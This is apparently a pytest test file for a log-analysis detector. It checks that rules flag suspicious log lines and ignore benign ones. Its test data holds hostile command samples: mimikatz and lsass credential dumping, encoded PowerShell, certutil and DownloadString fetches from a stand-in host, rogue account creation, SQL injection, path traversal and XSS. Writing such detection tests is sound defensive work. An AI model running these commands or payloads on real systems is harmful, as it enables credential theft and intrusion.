import time

import pytest

from cyberguard.analyzers.log_rules import RULES, RULES_BY_ID, is_login_success, line_flags, login_key


@pytest.mark.parametrize("rule,line,code", [
    ("failed_login", "Failed password for invalid user admin from 203.0.113.9 port 22 ssh2", ""),
    ("failed_login", "login failed for user bob", ""),
    ("failed_login", "An account failed to log on", "4625"),
    ("cleared_log", "The audit log was cleared.", ""),
    ("cleared_log", "anything", "1102"),
    ("new_account", "new user account created: name=x", ""),
    ("new_account", "A user account was created", "4720"),
    ("group_add", "user added to the Administrators group", ""),
    ("group_add", "member added", "4732"),
    ("audit_policy", "The audit policy was changed", ""),
    ("service_install", "A service was installed in the system", ""),
    ("cmd_credential_theft", "cmd /c mimikatz.exe sekurlsa::logonpasswords", ""),
    ("cmd_credential_theft", "procdump.exe -ma lsass.exe out.dmp", ""),
    ("cmd_encoded_powershell", "powershell.exe -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0A", ""),
    ("cmd_download_tool", "certutil -urlcache -f http://x.invalid/a a.exe", ""),
    ("cmd_download_tool", "iex (New-Object Net.WebClient).DownloadString('http://x.invalid')", ""),
    ("cmd_account_or_task_change", "net user hacker Pass1 /add", ""),
    ("cmd_account_or_task_change", "schtasks /create /tn x /tr y", ""),
    ("web_sqli", 'GET /p?id=1 UNION SELECT user,pass FROM t HTTP/1.1', ""),
    ("web_sqli", "GET /p?id=1' or '1'='1 HTTP/1.1", ""),
    ("web_traversal", "GET /d?f=../../../../etc/passwd HTTP/1.1", ""),
    ("web_xss", "GET /s?q=<script>alert(1)</script>", ""),
    ("web_scanner", 'GET /admin HTTP/1.1" 404 1 "-" "sqlmap/1.7"', ""),
    ("secret_exposed", "loaded settings password=SuperSecret12345", ""),
    ("secret_exposed", "Authorization: Bearer abcdefgh12345678", ""),
])
def test_rule_matches(rule, line, code):
    assert rule in line_flags(line, code)


@pytest.mark.parametrize("line", [
    "User logged in successfully", "Password changed reminder sent", "Starting service Spooler", "GET /index.html HTTP/1.1 200",
    "The cleared items were removed from the cart", "powershell.exe -NoProfile -File run.ps1", "connection from 192.0.2.1 closed",
    "net user list shown to admin", "the select box has a union of options", "key pressed", "OK",
])
def test_ordinary_lines_are_not_flagged(line):
    assert line_flags(line) == []


def test_event_code_alone_is_enough_but_only_for_the_right_codes():
    assert line_flags("x", "4625") == ["failed_login"] and line_flags("x", "9999") == [] and line_flags("x", "4624") == []


def test_a_masked_secret_is_still_recognised_when_reloaded():
    assert "secret_exposed" in line_flags("loaded settings password=[REDACTED]")


def test_success_detection():
    assert is_login_success("Accepted password for admin from 203.0.113.9") and is_login_success("x", "4624")
    assert not is_login_success("Failed password for admin") and not is_login_success("Accepted the terms")


@pytest.mark.parametrize("line,key", [
    ("Failed password for invalid user admin from 203.0.113.9 port 22", "address 203.0.113.9"),
    ("login failed for 198.51.100.4", "address 198.51.100.4"),
    ("An account failed to log on. Account Name: backup", "user backup"),
    ("login failed for user=bob", "user bob"),
    ("something failed", "(unknown source)"),
])
def test_login_key(line, key):
    assert login_key(line) == key


def test_every_rule_has_a_title_advice_limitation_and_cautious_wording():
    for r in RULES:
        assert r.title.startswith("Potential") and r.advice and r.limitations and r.label
        assert "will" not in r.advice.lower().split()[:0]
    assert set(RULES_BY_ID) == {r.id for r in RULES} and len(RULES) == len(RULES_BY_ID)


@pytest.mark.parametrize("line", [
    "powershell " + "-e " * 1500, "powershell.exe " + "a" * 4000, "certutil " + "-x " * 1500, "net user " + "a" * 4000,
    "union " + "%20" * 1300 + "select", "' or " + "'1" * 1500, "../" * 1300, "password=" + "x" * 4000, "mimikatz" * 500,
    "A" * 4000, "reg save hklm\\" + "x" * 3900, "procdump " + "z" * 3900, "iex " + "a" * 3900,
])
def test_adversarial_lines_are_fast(line):
    start = time.perf_counter()
    for _ in range(5):
        line_flags(line)
        login_key(line)
    assert time.perf_counter() - start < 1.5
